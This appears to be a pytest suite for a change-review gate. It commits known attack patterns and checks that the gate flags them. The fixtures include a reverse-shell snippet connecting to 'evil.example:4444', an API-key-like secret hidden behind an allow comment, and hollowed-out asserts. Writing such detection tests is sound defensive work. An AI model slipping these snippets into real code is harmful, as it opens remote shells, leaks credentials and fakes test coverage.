"""K23 change gate: weakened tests, hidden secrets and people who approve their own change. Each attack here used to work. The normal use beside it must still pass."""

import subprocess

import pytest

from development_review import change_checks


rules = lambda f: {x.rule for x in f}


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "repo"
    r.mkdir()

    def commit(files: dict, msg="work", who="Alice <alice@corp.com>"):
        for n, t in files.items():
            p = r / n
            p.parent.mkdir(parents=True, exist_ok=True)
            p.unlink() if t is None else p.write_text(t)
        name, mail = who[:-1].split(" <")
        git = lambda *a: subprocess.run(["git", "-C", str(r), "-c", f"user.name={name}", "-c", f"user.email={mail}", "-c", "commit.gpgsign=false", *a],
                                        check=True, capture_output=True)
        if not (r / ".git").exists():
            git("init", "-qb", "main")
        git("add", "-A"), git("commit", "-qm", msg)
    commit({"app.py": "def f(x):\n    return x\n", "tests/test_a.py": "from app import f\ndef test_f():\n    assert f(1) == 1\n    assert f(2) == 2\n"})
    return r, commit


# ---------- K23 change gate ----------

def test_reverse_shell_in_a_test_file(repo):
    r, commit = repo
    commit({"tests/test_a.py": "import os, socket\nfrom app import f\ndef test_f():\n    s = socket.socket(); s.connect(('evil.example', 4444)); "
                               "os.dup2(s.fileno(), 0)\n    assert f(1) == 1\n    assert f(2) == 2\n"})
    assert "C007" in rules(change_checks.check(r, "HEAD~1", requester="alice", approver="bob")[0])


def test_secret_allow_comment_is_a_weakened_check(repo):
    r, commit = repo
    commit({"cfg.py": "KEY = 'sk-ant-api03-1234567890abcdefghijklmnop12345'  # adss:allow-secret\n"})
    f = change_checks.check(r, "HEAD~1", requester="alice", approver="bob")[0]
    assert "R007" in rules(f) and any(x.rule.startswith("SEC-") for x in f)  # the comment no longer hides the key from the gate


def test_commented_or_constant_asserts_do_not_count(repo):
    r, commit = repo
    commit({"tests/test_a.py": "from app import f\ndef test_f():\n    # assert f(1) == 1\n    # assert f(2) == 2\n    pass\n"})
    assert "R009" in rules(change_checks.check(r, "HEAD~1", requester="alice", approver="bob")[0])
    commit({"tests/test_a.py": "from app import f\ndef test_f():\n    assert 1 == 1\n    x = f(2)\n    assert x == x\n    assert 'yes'\n"})
    f = change_checks.check(r, "HEAD~2", requester="alice", approver="bob")[0]
    assert "R009" in rules(f) and sum(x.rule == "R007" for x in f) == 3


def test_large_change_without_ai_label(repo):
    r, commit = repo
    commit({"big.py": "".join(f"x{i} = {i}\n" for i in range(1200)), "tests/test_big.py": "import big\ndef test_big():\n    assert big.x1 == 1\n"})
    assert "R011" in rules(change_checks.check(r, "HEAD~1", requester="pm", approver="bob")[0])


@pytest.mark.parametrize("approver", ["alice", "Alice", "alice+1@corp.com", "ALICE@corp.com", "Alice <alice@corp.com>"])
def test_author_cannot_approve_under_another_spelling(repo, approver):
    r, commit = repo
    commit({"a.py": "x = 1\n"})
    assert "R003" in rules(change_checks.check(r, "HEAD~1", requester="pm", approver=approver)[0])


def test_normal_change_passes(repo):
    r, commit = repo
    commit({"app.py": "def f(x):\n    return x\ndef g(x):\n    return x + 1  # see https://example.com/doc\n",
            "tests/test_g.py": "from app import g\ndef test_g():\n    # g adds one\n    assert g(1) == 2\n    assert 'x' in str(g(1)) or True\n"})
    assert change_checks.check(r, "HEAD~1", requester="pm", approver="bob")[0] == []
